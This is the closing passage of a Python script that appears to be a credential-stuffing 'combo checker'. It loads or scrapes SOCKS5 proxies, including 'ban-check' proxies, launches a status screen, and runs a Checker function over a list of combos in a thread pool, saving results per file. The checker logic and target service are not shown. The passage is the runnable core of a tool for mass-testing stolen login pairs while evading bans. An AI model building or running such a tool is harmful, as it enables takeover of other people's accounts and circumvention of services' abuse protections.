        print(DG + "  Select your SOCKS5 ban-check proxy file")
        banproxyload()

    if proxytype == "'5'":
        print(DW + "  Scraping proxies, please wait…")
        threading.Thread(target=get_proxies, daemon=True).start()
        while len(proxylist) == 0:
            time.sleep(1)

    os.makedirs(f"results/{fname}", exist_ok=True)

    if screen == "'1'":
        threading.Thread(target=cuiscreen, daemon=True).start()
    elif screen == "'2'":
        threading.Thread(target=logscreen, daemon=True).start()
    else:
        threading.Thread(target=cuiscreen, daemon=True).start()

    with concurrent.futures.ThreadPoolExecutor(max_workers=thread) as executor:
        futures = [executor.submit(Checker, combo) for combo in Combos]
        concurrent.futures.wait(futures)

    finishedscreen()


if __name__ == "__main__":
    Main()
